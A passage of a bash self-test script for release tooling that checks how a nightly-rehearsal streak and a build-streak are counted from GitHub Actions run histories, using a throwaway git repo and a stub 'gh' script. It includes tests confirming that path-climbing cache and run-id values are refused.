# record's C, never its head, and a night on other ids, or with no C, or two, resets the count. Then night_env on the
# same commits, and the reads themselves through a planted gh: the runs read in one call, its ETag sent back and a 304
# reused, each record read once, the floor kept.
selftest_streak() {
    case "$tmp" in /*) ;; *) echo "the scratch dir '$tmp' is not absolute" >&2; return 2 ;; esac
    case "$tmp" in *..*) echo "the scratch dir '$tmp' holds '..'" >&2; return 2 ;; esac
    local g="$tmp/sr" k=0 p0=$((pass + fail)) o rc c0 c1 c2 c3 c4 c5 c6 none=0123456789abcdef0123456789abcdef01234567
    sg() { git -C "$g" -c core.hooksPath=/dev/null -c user.name=t -c user.email=t@invalid -c commit.gpgsign=false "$@"; }
    mkdir -p "$g/scripts/release" "$g/contracts" && sg init -q || return 2
    printf 'a\n' > "$g/scripts/release/a.sh"; printf 'p\n' > "$g/$IDS_POLICY"
    sg add -A && sg commit -qm c0 && c0=$(sg rev-parse HEAD) || return 2
    printf 's\n' > "$g/$IDS_STOP"; sg add -A && sg commit -qm c1 && c1=$(sg rev-parse HEAD) || return 2
    printf 'x\n' > "$g/README"; sg add -A && sg commit -qm c2 && c2=$(sg rev-parse HEAD) || return 2
    printf 'b\n' > "$g/scripts/release/a.sh"; sg commit -qam c3 && c3=$(sg rev-parse HEAD) || return 2
    sg checkout -q --detach "$c2" && printf 't\n' > "$g/$IDS_STOP" && sg commit -qam c4 && c4=$(sg rev-parse HEAD) || return 2
    sg checkout -q --detach "$c2" && printf 'q\n' > "$g/$IDS_POLICY" && sg commit -qam c5 && c5=$(sg rev-parse HEAD) || return 2
    sg checkout -q --detach "$c2" && sg rm -q "$IDS_STOP" && mkdir -p "$g/$IDS_STOP" && printf 's\n' > "$g/$IDS_STOP/x" \
        && sg add -A && sg commit -qm c6 && c6=$(sg rev-parse HEAD) || return 2
    # the planted gh: rate_limit prints GHS_RATE; the runs read answers 200 with an ETag, then 304 to that ETag; gh run
    # download extracts GHS/art/RUN where gh would, or fails as gh does when the run has no such artifact
    local gs="$tmp/ghs"
    mkdir -p "$gs/bin" || return 2
    cat > "$gs/bin/gh" <<'GH'
#!/usr/bin/env bash
printf '%s\n' "$*" >> "$GHS/calls"
case " $* " in *" rate_limit "*) printf '%s\n' "${GHS_RATE:-5000 4000}"; exit 0 ;; esac
if [ "$1 $2" = "run download" ]; then
    run=$3 dir="" name="" repo=""; shift 3
    while [ $# -ge 2 ]; do case $1 in -D) dir=$2 ;; -n) name=$2 ;; -R) repo=$2 ;; esac; shift 2; done
    [ "$repo" = paiml/aprender ] && [ "$name" = release-rehearsal ] && [ -n "$dir" ] && [ -d "$GHS/art/$run" ] \
        || { echo "no artifact matches any of the names or patterns provided" >&2; exit 1; }
    mkdir -p "$dir" && cp -R "$GHS/art/$run/." "$dir/"; exit
fi
case "${GHS_RATE:-}" in *" 0") printf 'HTTP/2.0 403 Forbidden\r\n\r\n{"message": "API rate limit exceeded"}'; exit 1 ;; esac
case " $* " in *"/jobs?per_page=100 "*)
    a="$*"; a=${a#*/actions/runs/}; a=${a%%/*}
    if [ -e "$GHS/jobs/$a.json" ]; then cat "$GHS/jobs/$a.json"; [ -s "$GHS/jobs/$a.json" ]; exit; fi
    echo '{"total_count":2,"jobs":[{"name":"pick","status":"completed","conclusion":"success"},{"name":"preflight","status":"completed","conclusion":"skipped"}]}'; exit ;;
esac
for a in "$@"; do [ "$a" = 'If-None-Match: "e1"' ] && { printf 'HTTP/2.0 304 Not Modified\r\n\r\n'; exit 0; }; done
printf 'HTTP/2.0 200 OK\r\nEtag: "e1"\r\nContent-Type: application/json\r\n\r\n'; cat "$GHS/body.json"
GH
    chmod +x "$gs/bin/gh" || return 2
    nrec() { # nrec DIR C_ENV C_TXT: a night's record as its artifact holds it; "-" leaves that file without a C
        mkdir -p "$1/rehearsal" || return 2
        { [ "$2" = - ] || printf 'C=%s\n' "$2"; printf 'V=0.71.0\nSOURCE=.\n'; } > "$1/rehearsal/night.env" || return 2
        { [ "$3" = - ] || printf 'REHEARSAL 0.71.0 on %s\n' "$3"; printf 'VERDICT GREEN: planted\n'; } > "$1/night.txt"
    }
    hist() { # hist FILE CACHE GHS ROW... with ROW = run|YYYY-MM-DD|event|conclusion|attempt|head[|record[|jobs]], the
        # record C (default: head) kept in CACHE, C_ENV/C_TXT (the two sources apart), noc (night.env names no C), art (gh
        # holds it, C = head) or none (no artifact at all). jobs is what gh lists for the run: another lane's (other),
        # none (zero), no job of the pick's name (nopick), fewer than it counts (cut), no answer (unread), or by
        # default a rehearsal's, whose pick ran
        local f=$1 cd=$2 gd=$3 r id dd ev co at hd rs jb; shift 3
        printf 'run_id\tcreated_at\tbranch\tevent\tconclusion\tattempt\thead_sha\n' > "$f" || return 2
        mkdir -p "$gd/jobs" || return 2
        for r in "$@"; do
            IFS='|' read -r id dd ev co at hd rs jb <<< "$r"
            case $jb in
                "") ;;
                other) printf '{"total_count":2,"jobs":[{"name":"pick","status":"completed","conclusion":"skipped"},{"name":"pick C","status":"completed","conclusion":"failure"}]}' > "$gd/jobs/$id.json" ;;
                zero) printf '{"total_count":0,"jobs":[]}' > "$gd/jobs/$id.json" ;;
                nopick) printf '{"total_count":1,"jobs":[{"name":"pick C","status":"completed","conclusion":"skipped"}]}' > "$gd/jobs/$id.json" ;;
                cut) printf '{"total_count":2,"jobs":[{"name":"pick","status":"completed","conclusion":"skipped"}]}' > "$gd/jobs/$id.json" ;;
                unread) : > "$gd/jobs/$id.json" ;;
                *) return 2 ;;
            esac || return 2
            printf '%s\t%sT05:20:00Z\tmain\t%s\t%s\t%s\t%s\n' "$id" "$dd" "$ev" "$co" "$at" "$hd" >> "$f"
            case ${rs:-$hd} in
                none) ;;
                noc) nrec "$cd/rec/$id.$at" - "$hd" ;;
                art) nrec "$gd/art/$id" "$hd" "$hd" ;;
                */*) nrec "$cd/rec/$id.$at" "${rs%/*}" "${rs#*/}" ;;
                *) nrec "$cd/rec/$id.$at" "${rs:-$hd}" "${rs:-$hd}" ;;
            esac || return 2
        done
    }
    sr() { # sr NAME WANT_RC WANT_OUT REV ROW... ; SR_RATE and SR_FLAG set the planted rate and a flag
        local name=$1 wrc=$2 wout=$3 rev=$4 made=0 sgd; shift 4
        k=$((k + 1)); sgd="$tmp/sg$k"
        mkdir -p "$sgd" || made=1
        hist "$tmp/h$k.tsv" "$tmp/sc$k" "$sgd" "$@" || made=1
        [ "$made" = 0 ] || { printf '  BROKE %-48s fixture\n' "$name"; fail=$((fail + 1)); return; }
        rc=0; o=$(PATH="$gs/bin:$PATH" GHS="$tmp/sg$k" GHS_RATE="${SR_RATE:-5000 4000}" streak --commit "$rev" --repo "$g" \
            --history "$tmp/h$k.tsv" --as-of 2026-10-08 --cache "$tmp/sc$k" ${SR_FLAG:+"$SR_FLAG"} 2>&1) || rc=$?
        if [ "$rc" = "$wrc" ] && [[ $o == *"$wout"* ]]; then pass=$((pass + 1))
        else printf '  BROKE %-48s rc=%s (want %s): %s\n' "$name" "$rc" "$wrc" "$(printf '%s' "$o" | grep -v '^TARGET' | head -3 | tr '\n' '|')"; fail=$((fail + 1)); fi
    }
    local n6="1|2026-10-06|schedule|success|1" n7="2|2026-10-07|schedule|success|1" n8="3|2026-10-08|schedule|success|1"
    sr one_night_on_the_same_ids_is_ready 0 "RECEIPT run 3 night 2026-10-08 C $c2 head $c2 tree=" "$c2" "$n6|$c1" "$n7|$c2" "$n8|$c2"
    sr a_release_scripts_change_after_them_resets 1 "RESET run 3 (night 2026-10-08, C $c2): tree differ" "$c3" "$n6|$c1" "$n7|$c2" "$n8|$c2"
    sr a_stop_list_change_resets 1 "RESET run 3 (night 2026-10-08, C $c2): stop differ" "$c4" "$n6|$c1" "$n7|$c2" "$n8|$c2"
    sr a_policy_file_change_resets 1 "RESET run 3 (night 2026-10-08, C $c2): policy differ" "$c5" "$n6|$c1" "$n7|$c2" "$n8|$c2"
    sr a_night_on_other_ids_breaks_the_streak 1 "not ready: night 2026-10-08 was red (run 3, failure)" "$c2" "$n6|$c2" "$n7|$c2" "$n8|$c3"
    sr a_night_without_the_stop_list_resets 1 "C $c0): $c0 has no blob $IDS_STOP" "$c2" "$n6|$c1" "$n7|$c2" "$n8|$c0"
    sr a_c_not_in_the_repo_is_not_measured 2 "not_measured: night 2026-10-08 run 3: its C $none is not in" "$c2" "$n6|$c1" "$n7|$c2" "$n8|$c2|$none"
    sr a_pass_commit_without_the_stop_list_is_not_measured 2 "not_measured: the pass commit's ids cannot be read" "$c0" "$n6|$c0" "$n7|$c0" "$n8|$c0"
    sr a_stop_list_that_is_a_directory_is_not_measured 2 "has no blob $IDS_STOP" "$c6" "$n6|$c2" "$n7|$c2" "$n8|$c2"
    # a dispatched run on main is a night (operator, relayed verbatim 2026-10-11: "\"tonight\" is a concept we control"); a push is not
    sr a_dispatched_night_counts 0 "RECEIPT run 4 night 2026-10-08 C $c2 head $c2" "$c2" "$n6|$c1" "$n7|$c2" "4|2026-10-08|workflow_dispatch|success|1|$c2"
    sr a_red_dispatched_night_is_red 1 "not ready: night 2026-10-08 was red (run 4, failure)" "$c2" "$n6|$c2|none" "$n7|$c2|none" "4|2026-10-08|workflow_dispatch|failure|1|$c2|none"
    sr a_dispatched_night_on_other_ids_resets 1 "RESET run 4 (night 2026-10-08, C $c3)" "$c2" "$n6|$c2" "$n7|$c2" "4|2026-10-08|workflow_dispatch|success|1|$c3"
    sr push_runs_do_not_count 1 "not ready: night 2026-10-07 was red (run 2, failure)" "$c2" "$n6|$c1" "2|2026-10-07|schedule|failure|1|$c2|none" "4|2026-10-08|push|success|1|$none"
    sr a_running_night_on_the_same_ids_waits 0 "RECEIPT run 2 night 2026-10-07" "$c2" "0|2026-10-05|schedule|success|1|$c1" "$n6|$c1" "$n7|$c2" "3|2026-10-08|schedule||1|$c2"
    # keyed on C: the head is the workflow's commit, C the one the night measured
    sr a_night_counts_on_its_c_whatever_its_head 0 "RECEIPT run 3 night 2026-10-08 C $c2 head $c3" "$c2" "$n6|$c3|$c1" "$n7|$c3|$c2" "$n8|$c3|$c2"
    sr a_running_night_waits_whatever_its_head 0 "RECEIPT run 2 night 2026-10-07" "$c2" "0|2026-10-05|schedule|success|1|$c1" "$n6|$c1" "$n7|$c2" "3|2026-10-08|schedule||1|$c3|none"
    sr a_record_without_c_resets 1 "RESET run 3 (night 2026-10-08, C -): its night.env names no C" "$c2" "$n6|$c2" "$n7|$c2" "$n8|$c2|noc"
    sr sources_that_disagree_reset 1 "RESET run 3 (night 2026-10-08, C -): night.env names C $c2, night.txt $c1" "$c2" "$n6|$c2" "$n7|$c2" "$n8|$c2|$c2/$c1"
    sr a_missing_record_is_not_measured 2 "not_measured: night 2026-10-08 run 3: release-rehearsal of run 3 cannot be read: no artifact" "$c2" "$n6|$c2" "$n7|$c2" "$n8|$c2|none"
    sr a_night_past_the_need_is_not_read 0 "(streak=1 total=1 need=1)" "$c2" "$n6|$c2|none" "$n7|$c2|none" "$n8|$c2"
    sr a_red_night_needs_no_record 1 "not ready: night 2026-10-08 was red (run 3, failure)" "$c2" "$n6|$c2|none" "$n7|$c2|none" "3|2026-10-08|schedule|failure|1|$c2|none"
    sr a_green_at_attempt_two_needs_no_record 1 "not ready: night 2026-10-08 was red (run 3, success only at attempt 2" "$c2" "$n6|$c2|none" "$n7|$c2|none" "3|2026-10-08|schedule|success|2|$c2|none"
    sr a_reset_ends_the_walk 1 "not ready: night 2026-10-08 was red (run 3, failure)" "$c2" "$n6|$c2|none" "$n7|$c2|none" "$n8|$c3"
    SR_RATE="5000 999" sr a_record_read_under_the_floor_is_not_measured 2 "not_measured: night 2026-10-08 run 3: core remaining 999 under 1000" "$c2" "$n6|$c2" "$n7|$c2" "$n8|$c2|art"
    SR_RATE="5000 999" SR_FLAG="--release-path" sr the_pass_start_reads_a_record_under_the_floor 0 "RECEIPT run 3 night 2026-10-08 C $c2 head $c2" "$c2" "$n6|$c2" "$n7|$c2" "$n8|$c2|art"
    # #8388: the workflow runs every lane, so a run whose pick was skipped is another lane's and no night of this count.
    # Only a job list that shows it skipped says so: no jobs, no pick, or a list not read leaves the run in the count.
    local o9="9|2026-10-08|workflow_dispatch"
    sr another_lanes_failure_does_not_reset 0 "RECEIPT run 3 night 2026-10-08 C $c2 head $c2" "$c2" "$n6|$c1" "$n7|$c2" "$n8|$c2" "$o9|failure|1|$c2|none|other"
    sr another_lanes_success_needs_no_record 0 "RECEIPT run 3 night 2026-10-08 C $c2 head $c2" "$c2" "$n7|$c2" "$n8|$c2" "$o9|success|1|$c2|none|other"
    sr another_lanes_retried_success_does_not_reset 0 "RECEIPT run 3 night 2026-10-08 C $c2 head $c2" "$c2" "$n7|$c2" "$n8|$c2" "$o9|success|2|$c2|none|other"
    sr another_lanes_running_night_does_not_mask 0 "RECEIPT run 3 night 2026-10-08 C $c2 head $c2" "$c2" "$n7|$c1" "$n8|$c2" "$o9||1|$c2|none|other"
    # a day with other lanes' runs only is a missed rehearsal: never the green of the night before, whatever they ended as
    local missed="not_measured: night 2026-10-08: only other lanes of nightly.yml ran, the rehearsal did not"
    sr a_missed_night_of_other_lanes_red_is_not_measured 2 "$missed" "$c2" "$n7|$c2" "3|2026-10-08|schedule|failure|1|$c2|none|other"
    sr a_missed_night_of_other_lanes_green_is_not_measured 2 "$missed" "$c2" "$n7|$c2" "$n8|$c2|none|other" "$o9|success|1|$c2|none|other"
    sr a_missed_night_of_other_lanes_running_is_not_measured 2 "$missed" "$c2" "$n7|$c2" "3|2026-10-08|schedule||1|$c2|none|other"
    sr only_another_lanes_runs_are_not_measured 2 "$missed" "$c2" "$n8|$c2|none|other"
    sr a_missed_night_under_a_running_one_is_not_measured 2 "not_measured: night 2026-10-07: only other lanes" "$c2" "$n6|$c2" "$n7|$c2|none|other" "3|2026-10-08|schedule||1|$c2|none"
    sr a_night_with_no_run_yet_is_named 0 "MISSED night 2026-10-08: no run of nightly.yml on main" "$c2" "$n7|$c2"
    sr a_night_with_no_run_then_a_gap_is_not_measured 2 "MISSED night 2026-10-08: no run of nightly.yml on main" "$c2" "$n6|$c2"
    sr a_rehearsal_failure_among_other_lanes_is_red 1 "not ready: night 2026-10-08 was red (run 3, failure)" "$c2" "$n7|$c2" "3|2026-10-08|schedule|failure|1|$c2|none" "$o9|success|1|$c2|none|other"
    sr a_run_that_never_started_is_red_unread 1 "not ready: night 2026-10-08 was red (run 3, startup_failure)" "$c2" "$n7|$c2" "3|2026-10-08|schedule|startup_failure|1|$c2|none|unread"
    sr a_failure_with_no_jobs_is_red 1 "not ready: night 2026-10-08 was red (run 3, failure)" "$c2" "$n7|$c2" "3|2026-10-08|schedule|failure|1|$c2|none|zero"
    sr a_failure_with_no_pick_job_is_red 1 "not ready: night 2026-10-08 was red (run 3, failure)" "$c2" "$n7|$c2" "3|2026-10-08|schedule|failure|1|$c2|none|nopick"
    sr a_cut_job_list_is_not_measured 2 "not_measured: night 2026-10-08 run 3: the jobs of run 3 are cut short" "$c2" "$n7|$c2" "3|2026-10-08|schedule|failure|1|$c2|none|cut"
    sr an_unread_job_list_is_not_measured 2 "not_measured: night 2026-10-08 run 3: the jobs of run 3 cannot be read" "$c2" "$n7|$c2" "3|2026-10-08|schedule|failure|1|$c2|none|unread"
    # the job the count reads the lane from is the workflow's, and runs on the rehearsal's lane alone
    o=$(awk '/^  rehearsal-pick:$/ { f = 1; next } /^  [a-z]/ { f = 0 } f && /^    (name|if|needs):/' "$REHEARSAL_WF")
    local cron='20 5 * * *' # the rehearsal's own start, of nightly.yml's ten
    if [ "$o" = "    name: ${LANE_JOB:-}
    if: ((github.event_name == 'schedule' && github.event.schedule == '$cron') || (github.event_name == 'workflow_dispatch' && inputs.lane == 'release-rehearsal'))" ]; then pass=$((pass + 1))
    else printf '  BROKE %-48s %s\n' the_lane_job_is_the_rehearsals "$o"; fail=$((fail + 1)); fi
    printf 'run_id\tcreated_at\tbranch\tevent\tconclusion\tattempt\n' > "$tmp/h6col.tsv"
    rc=0; o=$(streak --commit "$c2" --repo "$g" --history "$tmp/h6col.tsv" --as-of 2026-10-08 --cache "$tmp/sc6col" 2>&1) || rc=$?
    if [ "$rc" = 2 ] && [[ $o == *"not a seven-column run history"* ]]; then pass=$((pass + 1))
    else printf '  BROKE %-48s rc=%s (want 2): %s\n' a_six_column_history_is_not_measured "$rc" "$o"; fail=$((fail + 1)); fi
    rc=0; o=$(streak --commit "$c2" --repo "$g" --cache "$tmp/scx" 2>&1) || rc=$?
    if [ "$rc" = 3 ]; then pass=$((pass + 1)); else printf '  BROKE %-48s rc=%s (want 3)\n' a_count_with_no_date_is_a_caller_error "$rc"; fail=$((fail + 1)); fi
    # the cache is written to and nowhere else: a --cache or a run id that climbs out of it is refused
    rc=0; o=$(streak --commit "$c2" --repo "$g" --as-of 2026-10-08 --cache "$tmp/a/../scx" 2>&1) || rc=$?
    if [ "$rc" = 3 ] && [[ $o == *"holds '..'"* ]]; then pass=$((pass + 1))
    else printf '  BROKE %-48s rc=%s (want 3): %s\n' a_cache_that_climbs_is_a_caller_error "$rc" "$o"; fail=$((fail + 1)); fi
    # a relative --cache is the caller's directory's: the walk reads the lanes and gets as far as the record gh does not hold
    rc=0; o=$(cd "$tmp" && PATH="$gs/bin:$PATH" GHS="$tmp/sg1" streak --commit "$c2" --repo "$g" --history "$tmp/h1.tsv" --as-of 2026-10-08 --cache screl 2>&1) || rc=$?
    if [ "$rc" = 2 ] && [[ $o == *"release-rehearsal of run 3 cannot be read"* ]]; then pass=$((pass + 1))
    else printf '  BROKE %-48s rc=%s (want 2): %s\n' a_relative_cache_is_taken "$rc" "$o"; fail=$((fail + 1)); fi
    rl() { # rl NAME WANT CACHE RUN ATTEMPT: run_lane refuses it, rc 2
        rc=0; o=$(PATH="$gs/bin:$PATH" GHS="$tmp/sg1" run_lane "$3" "$4" "$5" success 2>&1) || rc=$?
        if [ "$rc" = 2 ] && [[ $o == *"$2"* ]]; then pass=$((pass + 1))
        else printf '  BROKE %-48s rc=%s (want 2): %s\n' "$1" "$rc" "$o"; fail=$((fail + 1)); fi
    }
    rl a_relative_lane_cache_is_refused "is not absolute" "rl" 1 1
    rl a_lane_cache_that_climbs_is_refused "holds '..'" "$tmp/a/../rl" 1 1
    rl a_run_that_is_no_id_is_refused "is not a run id" "$tmp/rl" ../../1 1
    rl an_attempt_that_is_no_number_is_refused "is not a run id" "$tmp/rl" 1 x/1
    # night_env: the ids of the night's commit, or IDS=- with the reason, which the judge turns red
    ne() { # ne NAME C WANT_LINE
        local ned
        ned=$(mktemp -d "$tmp/ne.XXXXXX") || return 2
        night_env "$ned" "$2" 0.71.0 "$g" || return 2
        if grep -qxF -- "$3" "$ned/night.env"; then pass=$((pass + 1))
        else printf '  BROKE %-48s want "%s": %s\n' "$1" "$3" "$(grep '^IDS' "$ned/night.env" | tr '\n' '|')"; fail=$((fail + 1)); fi
    }
    ne a_night_records_its_commits_ids "$c1" "IDS=$(release_ids "$g" "$c1")"
    ne a_night_without_the_stop_list_records_why "$c0" "IDS_WHY=$c0 has no blob $IDS_STOP"
    # AGE (#5062): C's distance down main's first parents, read from the checkout's origin/main
    # main is a merge of c4 into c3: c4 is reachable from main but not on its first parents
    local mm; mm=$(sg commit-tree "$c3^{tree}" -p "$c3" -p "$c4" -m merge) && sg update-ref refs/remotes/origin/main "$mm" || return 2
    ne a_night_records_how_far_c_is_down_main "$c1" "AGE=main~3 (main ${mm:0:10})"
    ne a_c_off_main_records_why "$c4" "AGE_WHY=$c4 is not on the first parents of main ${mm:0:10}"
    local da="$tmp/ne-age"
    fixture_night "$da" && night_env "$da" "$c1" 0.71.0 "$g" || return 2
    o=$(judge "$da" 2>&1)
    if [[ $o == *"AGE   C is main~3 (main ${mm:0:10}) at the night's start"* ]]; then pass=$((pass + 1))
    else printf '  BROKE %-48s %s\n' the_verdict_prints_cs_age "$(printf '%s' "$o" | grep '^AGE' | head -1)"; fail=$((fail + 1)); fi
    sg update-ref -d refs/remotes/origin/main || return 2
    ne a_checkout_without_main_records_why "$c1" "AGE_WHY=the checkout has no origin/main"
    local d="$tmp/ne-judge"
    fixture_night "$d" && night_env "$d" "$c0" 0.71.0 "$g" || return 2
    rc=0; o=$(judge "$d" 2>&1) || rc=$?
    if [ "$rc" = 1 ] && [[ $o == *"RED   ids not recorded ($c0 has no blob $IDS_STOP)"* ]]; then pass=$((pass + 1))
    else printf '  BROKE %-48s rc=%s (want 1)\n' a_night_on_a_tree_without_the_list_is_red "$rc"; fail=$((fail + 1)); fi
    # the reads: every run's head is c3, on other ids; each record names the C its night measured
    jq -n --arg a "$c1" --arg b "$c2" --arg h "$c3" '{workflow_runs: [
        {id: 3, created_at: "2026-10-08T05:20:00Z", head_branch: "main", event: "schedule", conclusion: "success", run_attempt: 1, head_sha: $h},
        {id: 2, created_at: "2026-10-07T05:20:00Z", head_branch: "main", event: "schedule", conclusion: "success", run_attempt: 1, head_sha: $h},
        {id: 1, created_at: "2026-10-06T05:20:00Z", head_branch: "main", event: "schedule", conclusion: "success", run_attempt: 1, head_sha: $h},
        {id: 4, created_at: "2026-10-09T05:20:00Z", head_branch: "main", event: "schedule", conclusion: null, run_attempt: 1, head_sha: $h}]}' > "$gs/body.json" || return 2
    nrec "$gs/art/3" "$c2" "$c2" && nrec "$gs/art/2" "$c2" "$c2" && nrec "$gs/art/1" "$c1" "$c1" || return 2
    rd() { # rd NAME WANT_RC WANT_OUT WANT_RUNS_CALLS WANT_ETAG_CALLS WANT_RECORD_READS [RATE [FLAG]]
        rc=0; o=$(PATH="$gs/bin:$PATH" GHS="$gs" GHS_RATE="${7:-5000 4000}" streak --commit "$c2" --repo "$g" --as-of 2026-10-08 --cache "$gs/cache" ${8:+"$8"} 2>&1) || rc=$?
        local runs etag dl
        runs=$(grep -c 'actions/workflows/nightly.yml/runs?branch=main&per_page=60' "$gs/calls" 2>/dev/null)
        etag=$(grep -c 'If-None-Match: "e1"' "$gs/calls" 2>/dev/null)
        dl=$(grep -c '^run download ' "$gs/calls" 2>/dev/null)
        if [ "$rc" = "$2" ] && [[ $o == *"$3"* ]] && [ "${runs:-0}" = "$4" ] && [ "${etag:-0}" = "$5" ] && [ "${dl:-0}" = "$6" ]; then pass=$((pass + 1))
        else printf '  BROKE %-48s rc=%s (want %s) runs=%s etag=%s records=%s: %s\n' "$1" "$rc" "$2" "${runs:-0}" "${etag:-0}" "${dl:-0}" "$(printf '%s' "$o" | grep -v '^TARGET' | head -2 | tr '\n' '|')"; fail=$((fail + 1)); fi
    }
    rd the_first_read_is_one_call_and_one_record 0 "RECEIPT run 3 night 2026-10-08 C $c2 head $c3" 1 0 1
    rd the_second_read_sends_the_etag_and_keeps_the_records 0 "RECEIPT run 3 night 2026-10-08 C $c2 head $c3" 2 1 1
    rd a_read_under_the_floor_is_not_measured 2 "not_measured: core remaining 999 under 1000" 2 1 1 "5000 999"
    rd the_pass_start_reads_under_the_floor 0 "RECEIPT run 3 night 2026-10-08 C $c2 head $c3" 3 2 1 "5000 999" --release-path
    rd a_refused_read_at_the_pass_start_is_still_not_measured 2 "not_measured: workflow runs read: HTTP 403" 4 3 1 "5000 0" --release-path
    printf '  %s streak rows\n' "$((pass + fail - p0))"
}

# --streak --build-streak (NIGHTLY-001 #8010): delegates to nightly_greens.sh --build-streak, reading BUILD_WORKFLOW
# and CLEANROOM_CHECK once from nightly_greens.sh; live API reads keep ETag, job cache, rate floor and fail closed.
selftest_build_streak() {
    local p0=$((pass + fail)) k=0 o rc bs_dir="$tmp/bs"
    mkdir -p "$bs_dir/bin" || return 2
    cat > "$bs_dir/bin/gh" <<'GH'
#!/usr/bin/env bash
printf '%s\n' "$*" >> "$GHS/calls"
case " $* " in *" rate_limit "*) printf '%s\n' "${GHS_RATE:-5000 4000}"; exit 0 ;; *"/jobs?per_page=100"*) cat "$GHS/jobs.json"; exit 0 ;; esac
case "${GHS_HTTP:-200}" in 200) ;; *) printf 'HTTP/2.0 %s Error\r\n\r\n{"message":"err"}' "$GHS_HTTP"; exit 0 ;; esac
for a in "$@"; do [ "$a" = 'If-None-Match: "be1"' ] && { printf 'HTTP/2.0 304 Not Modified\r\n\r\n'; exit 0; }; done
printf 'HTTP/2.0 200 OK\r\nEtag: "be1"\r\nContent-Type: application/json\r\n\r\n'; cat "$GHS/body.json"
GH
    chmod +x "$bs_dir/bin/gh" || return 2
    bsh() { # bsh NAME WANT_RC WANT_OUT FILE [EXTRA...]
        local name=$1 wrc=$2 wout=$3 hf=$4; shift 4; k=$((k + 1)); rc=0
        o=$(streak --build-streak --history "$hf" --cache "$bs_dir/hc$k" "$@" 2>&1) || rc=$?
        if [ "$rc" = "$wrc" ] && [[ $o == *"$wout"* ]]; then pass=$((pass + 1))
        else printf '  BROKE %-48s rc=%s (want %s): %s\n' "$name" "$rc" "$wrc" "$(printf '%s' "$o" | head -2 | tr '\n' '|')"; fail=$((fail + 1)); fi
    }
    printf 'tag\tcreated_at\tclean_room\nbuild-0.76.0\t2026-12-01T10:00:00Z\tsuccess\nbuild-0.75.1\t2026-11-28T10:00:00Z\tsuccess\n' > "$bs_dir/ok.tsv"
    printf 'tag\tcreated_at\tclean_room\n' > "$bs_dir/cold.tsv"
    printf 'tag\tcreated_at\tclean_room\nbuild-0.76.0\t2026-12-01T10:00:00Z\tfailure\n' > "$bs_dir/red.tsv"
    printf 'tag\tcreated_at\tclean_room\nbuild-0.76.0\t2026-12-01T10:00:00Z\t\n' > "$bs_dir/run.tsv"
    printf 'tag\tcreated\tclean\n' > "$bs_dir/badhdr.tsv"
    bsh build_streak_ready_prints_receipt 0 "RECEIPT build build-0.76.0 created 2026-12-01T10:00:00Z check clean-room state success" "$bs_dir/ok.tsv"
    bsh build_streak_cold_start_fails_closed 1 "cold start, no build-* tag has a passed clean-room (streak=0 need=1)" "$bs_dir/cold.tsv"
    bsh build_streak_red_newest_is_not_ready 1 "build-0.76.0 clean-room was failure (streak=0 need=1)" "$bs_dir/red.tsv"
    bsh build_streak_running_is_not_measured 2 "not_measured: build-0.76.0 clean-room has no result yet" "$bs_dir/run.tsv"
    bsh build_streak_wrong_header_is_caller_error 3 "the build history header is not tag, created_at, clean_room" "$bs_dir/badhdr.tsv"
    bsh build_streak_accepts_commit_and_as_of_from_prepare_bump 0 "RECEIPT build build-0.76.0 created 2026-12-01T10:00:00Z check clean-room state success" "$bs_dir/ok.tsv" --commit HEAD --as-of 2026-12-01
    # Live API fetch tests through planted gh
    local api="$bs_dir/api"
    mkdir -p "$api" || return 2
    printf '{"workflow_runs":[{"id":901,"head_branch":"build-0.76.0","created_at":"2026-12-01T10:00:00Z","conclusion":"success","run_attempt":1},{"id":900,"head_branch":"main","created_at":"2026-12-02T10:00:00Z","conclusion":"failure","run_attempt":1}]}\n' > "$api/body.json"
    printf '{"total_count":2,"jobs":[{"name":"build","status":"completed","conclusion":"success"},{"name":"clean-room","status":"completed","conclusion":"success"}]}\n' > "$api/jobs.json"
    bsa() { # bsa NAME WANT_RC WANT_OUT WANT_RUNS WANT_ETAG WANT_JOBS [RATE [HTTP [FLAG]]]
        rc=0; o=$(PATH="$bs_dir/bin:$PATH" GHS="$api" GHS_RATE="${7:-5000 4000}" GHS_HTTP="${8:-200}" streak --build-streak --cache "$api/cache" ${9:+"$9"} 2>&1) || rc=$?
        local runs etag jobs
        runs=$(grep -c 'actions/workflows/build-release.yml/runs?per_page=60' "$api/calls" 2>/dev/null)
        etag=$(grep -c 'If-None-Match: "be1"' "$api/calls" 2>/dev/null)
        jobs=$(grep -c 'actions/runs/901/attempts/1/jobs?per_page=100' "$api/calls" 2>/dev/null)
        if [ "$rc" = "$2" ] && [[ $o == *"$3"* ]] && [ "${runs:-0}" = "$4" ] && [ "${etag:-0}" = "$5" ] && [ "${jobs:-0}" = "$6" ]; then pass=$((pass + 1))
        else printf '  BROKE %-48s rc=%s (want %s) runs=%s etag=%s jobs=%s: %s\n' "$1" "$rc" "$2" "${runs:-0}" "${etag:-0}" "${jobs:-0}" "$(printf '%s' "$o" | head -2 | tr '\n' '|')"; fail=$((fail + 1)); fi
    }
    bsa build_streak_first_read_fetches_runs_and_jobs 0 "RECEIPT build build-0.76.0 created 2026-12-01T10:00:00Z check clean-room state success" 1 0 1
    bsa build_streak_second_read_sends_etag_and_reuses_jobs 0 "RECEIPT build build-0.76.0 created 2026-12-01T10:00:00Z check clean-room state success" 2 1 1
    bsa build_streak_rate_floor_blocks_fetch 2 "not_measured: core remaining 999 under 1000" 2 1 1 "5000 999"
    bsa build_streak_release_path_lifts_floor 0 "RECEIPT build build-0.76.0 created 2026-12-01T10:00:00Z check clean-room state success" 3 2 1 "5000 999" 200 --release-path
    bsa build_streak_http_404_is_not_measured_not_cold_start 2 "not_measured: build workflow runs read: HTTP 404" 4 3 1 "5000 4000" 404
    bse() { # bse NAME WANT_RC WANT_OUT BODY_JSON JOBS_JSON [ABSENT_CACHE_REL]
        local name=$1 wrc=$2 wout=$3 abs=${6:-}; k=$((k + 1)); local d="$bs_dir/e$k"
        mkdir -p "$d" && printf '%s\n' "$4" > "$d/body.json" && printf '%s\n' "$5" > "$d/jobs.json" || return 2
        rc=0; o=$(PATH="$bs_dir/bin:$PATH" GHS="$d" GHS_RATE="5000 4000" GHS_HTTP=200 streak --build-streak --cache "$d/cache" 2>&1) || rc=$?
        if [ "$rc" = "$wrc" ] && [[ $o == *"$wout"* ]] && { [ -z "$abs" ] || [ ! -e "$d/cache/$abs" ]; }; then pass=$((pass + 1))
        else printf '  BROKE %-48s rc=%s (want %s) abs=%s: %s\n' "$name" "$rc" "$wrc" "${abs:--}" "$(printf '%s' "$o" | head -2 | tr '\n' '|')"; fail=$((fail + 1)); fi
    }
